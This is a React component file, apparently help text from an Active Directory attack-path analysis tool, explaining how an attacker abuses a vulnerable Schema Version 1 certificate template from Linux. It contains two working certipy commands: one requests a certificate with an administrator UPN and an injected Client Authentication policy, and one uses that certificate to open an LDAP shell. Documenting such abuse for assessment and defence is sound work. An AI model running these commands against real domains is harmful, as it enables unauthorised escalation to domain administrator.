// Copyright 2026 Specter Ops, Inc.
//
// Licensed under the Apache License, Version 2.0
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.
//
// SPDX-License-Identifier: Apache-2.0

import { Typography } from 'doodle-ui';
import { FC } from 'react';
import CodeController from '../CodeController/CodeController';

const LinuxAbuse: FC = () => {
    return (
        <>
            <Typography variant='body2'>An attacker may perform this attack in the following steps:</Typography>
            <Typography variant='body2'>
                <b>Step 1</b>: Use Certipy to request enrollment in the affected Schema Version 1 template, specifying
                the target principal in the SAN and injecting the Client Authentication application policy OID:
            </Typography>
            <CodeController>
                {`certipy req \\
                    -u 'attacker@corp.local' -p 'Passw0rd!' \\
                    -dc-ip '10.0.0.100' -target 'ca.corp.local' \\
                    -ca 'corp-DC-CA' -template 'WebServer' \\
                    -upn 'administrator@corp.local' -application-policies '1.3.6.1.5.5.7.3.2'`}
            </CodeController>
            <Typography variant='body2'>
                <b>Step 2</b>: Authenticate as the target principal over Schannel using the certificate obtained in Step
                1 (PKINIT fails when the template retains a non-authentication EKU such as Server Authentication,
                whereas Schannel honors the injected Client Authentication application policy):
            </Typography>
            <Typography component={'pre'}>{'certipy auth -pfx administrator.pfx -dc-ip 10.0.0.100 -ldap-shell'}</Typography>
        </>
    );
};

export default LinuxAbuse;
